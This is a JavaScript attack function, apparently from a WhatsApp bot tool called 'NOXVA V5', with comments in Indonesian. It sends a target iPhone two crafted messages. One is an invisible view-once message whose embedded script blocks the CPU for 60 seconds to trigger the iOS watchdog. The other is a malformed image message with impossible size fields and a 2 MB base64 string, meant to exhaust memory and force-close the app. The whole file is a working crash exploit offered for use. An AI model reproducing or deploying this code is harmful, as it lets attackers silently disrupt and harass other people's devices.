/**
 * NOXVA V5 - Force Close INVISIBLE (iOS Edition)
 * Vectors: WKWebView Watchdog + Native NSData Jetsam
 * Wrapper: viewOnceMessage (Invisible)
 */

async function fcIOS(sock, target) {
  try {
    const tagBuka  = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
    const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

    // ============================================================
    // STAGE 1 — WKWebView Watchdog Kill (0x8badf00d)
    // iOS Watchdog bunuh proses kalau main thread hang > 20s.
    // Ditahan sampai 60 detik biar sistem operasi naikin "Kill Flag".
    // ============================================================
    const jsPayload = [
      tagBuka,
      '(function(){',
      'try{',
      '  var d=Date.now();',
      '  var a=[];',
      '  while(Date.now()-d < 60000){', // 60 detik block
      '    a.push(new Array(10000).fill(1));',
      '    if(a.length>100){ a=[]; }', // Reset biar gak OOM cepet, biar CPU spin
      '  }',
      '}catch(e){}',
      '})();',
      tagTutup
    ].join('\n');

    const richMsg = {
      viewOnceMessage: {
        message: {
          messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
          richResponseMessage: {
            messageType: 1,
            unifiedResponse: {
              data: Buffer.from(JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "ios_" + Date.now().toString(36),
                sections: [{
                  __typename: "GenAIUnifiedResponseSection",
                  view_model: {
                    __typename: "GenAISingleLayoutViewModel",
                    primitive: {
                      __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                      trusted_sources: [],
                      payload: jsPayload
                    }
                  }
                }]
              })).toString("base64")
            }
          }
        }
      }
    };

    const m1 = generateWAMessageFromContent(target, richMsg, { userJid: target });
    await sock.relayMessage(target, m1.message, { messageId: m1.key.id, noSelfSync: true });

    await new Promise(r => setTimeout(r, 800));

    // ============================================================
    // STAGE 2 — NSData Jetsam Kill (Memory OOM)
    // iOS alokasi buffer dari fileLength. Kalau diisi angka 10^29,
    // CoreFoundation langsung mati karena alokasi memori mustahil.
    // ============================================================
    const viewOnceBomb = {
      groupStatusMentionMessage: {
        message: {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: {
                header: {
                  imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc",
                    mimetype: "image/jpeg",
                    fileSha256: "PWTAJAHWUO0xqO802IsTrNwx8j5QN1eD+sT3gpUTWis=",
                    fileLength: "99999999999999999999999999999", // 10^29 bytes
                    caption: "",
                    height: 99999, width: 99999,
                    mediaKey: "QOByaM/siGh1h0k1sWbG69l7wHUgSR0tyCaUaKYal/0=",
                    fileEncSha256: "AljbB1V/hf9gKsEzoeu2s+GvEa41VXy9MrKkj8Tea54=",
                    directPath: "/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc",
                    mediaKeyTimestamp: "1778142659",
                    viewOnce: true,
                    scansSidecar: "A".repeat(2000000) + "===", // Paksa parser base64 loop
                    scanLengths: [9223372036854775807, 9223372036854775807]
                  },
                  title: "", hasMediaAttachment: true
                },
                body: { text: "\u0000" },
                nativeFlowMessage: { buttons: [] },
                contextInfo: { isForwarded: true, forwardingScore: 999 }
              }
            }
          }
        }
      }
    };

    const m2 = generateWAMessageFromContent(target, viewOnceBomb, {});
    await sock.relayMessage(target, m2.message, { messageId: m2.key.id, noSelfSync: true });

  } catch (e) {
    console.error('[FC-IOS]', e.message);
  }
}
